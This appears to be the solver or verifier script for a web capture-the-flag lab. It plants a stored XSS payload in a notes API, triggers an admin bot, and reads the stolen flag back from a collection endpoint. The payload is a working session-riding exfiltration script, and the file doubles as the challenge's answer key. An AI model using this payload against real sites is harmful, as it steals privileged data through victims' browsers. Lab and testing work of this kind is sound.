"""Store an XSS payload, trigger the host admin bot, and read the collected flag."""

from __future__ import annotations

import json
import re
import secrets
import shutil
import subprocess
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

import yaml

CHALLENGE_DIR = Path(__file__).resolve().parents[1]
TARGET = yaml.safe_load((CHALLENGE_DIR / "challenge.yml").read_text(encoding="utf-8"))["lab"]["target"].rstrip("/")


def find_bot() -> Path:
    for base in (Path(__file__).resolve(), *Path(__file__).resolve().parents):
        candidate = base / "scripts" / "xss_bot.mjs"
        if candidate.is_file():
            return candidate
    raise ValueError("scripts/xss_bot.mjs tidak ditemukan.")


def request_json(path: str, *, method: str = "GET", payload: dict | None = None) -> tuple[int, dict]:
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    headers = {"Content-Type": "application/json"} if data is not None else {}
    request = urllib.request.Request(f"{TARGET}{path}", data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(request, timeout=8) as response:
            return response.status, json.loads(response.read().decode("utf-8"))
    except urllib.error.HTTPError as exc:
        return exc.code, {"error": exc.read().decode("utf-8", "replace")}


def extract_flag() -> str:
    node = shutil.which("node")
    if not node:
        raise ValueError("Node.js tidak ditemukan di PATH.")
    bot = find_bot()

    status, notes = request_json("/api/notes")
    if status != 200 or not isinstance(notes, list):
        raise ValueError("GET /api/notes gagal.")

    marker = "xssbot-" + secrets.token_hex(6)
    payload = (
        "<img src=x onerror=\"fetch('/api/admin/flag').then(r=>r.text())"
        ".then(f=>fetch('/api/collect',{method:'POST',headers:{'Content-Type':'application/json'},"
        "body:JSON.stringify({value:'" + marker + "|'+f})}))\">"
    )
    status, stored = request_json("/api/notes", method="POST", payload={"text": payload})
    if status != 201 or stored.get("text") != payload:
        raise ValueError("Payload XSS tidak tersimpan utuh.")

    completed = subprocess.run(
        [node, str(bot), TARGET],
        capture_output=True,
        text=True,
        timeout=45,
        cwd=str(bot.parents[1]),
    )
    if completed.returncode != 0:
        detail = (completed.stderr or completed.stdout or "").strip()[:200]
        raise ValueError(f"Admin bot gagal (exit {completed.returncode}): {detail}")

    deadline = time.monotonic() + 12.0
    last_items: list[str] = []
    while time.monotonic() < deadline:
        status, collected = request_json("/api/collect")
        if status == 200 and isinstance(collected.get("items"), list):
            last_items = [str(item) for item in collected["items"]]
            for item in last_items:
                if marker in item:
                    match = re.search(r"LKS\{[^}]+\}", item)
                    if match:
                        return match.group(0)
        time.sleep(0.4)

    raise ValueError(f"Tidak ada hasil eksfiltrasi dengan marker {marker}; item terakhir: {last_items[-2:]}")


def main() -> int:
    try:
        print(extract_flag())
    except Exception as exc:  # noqa: BLE001
        print(f"Verifier gagal: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
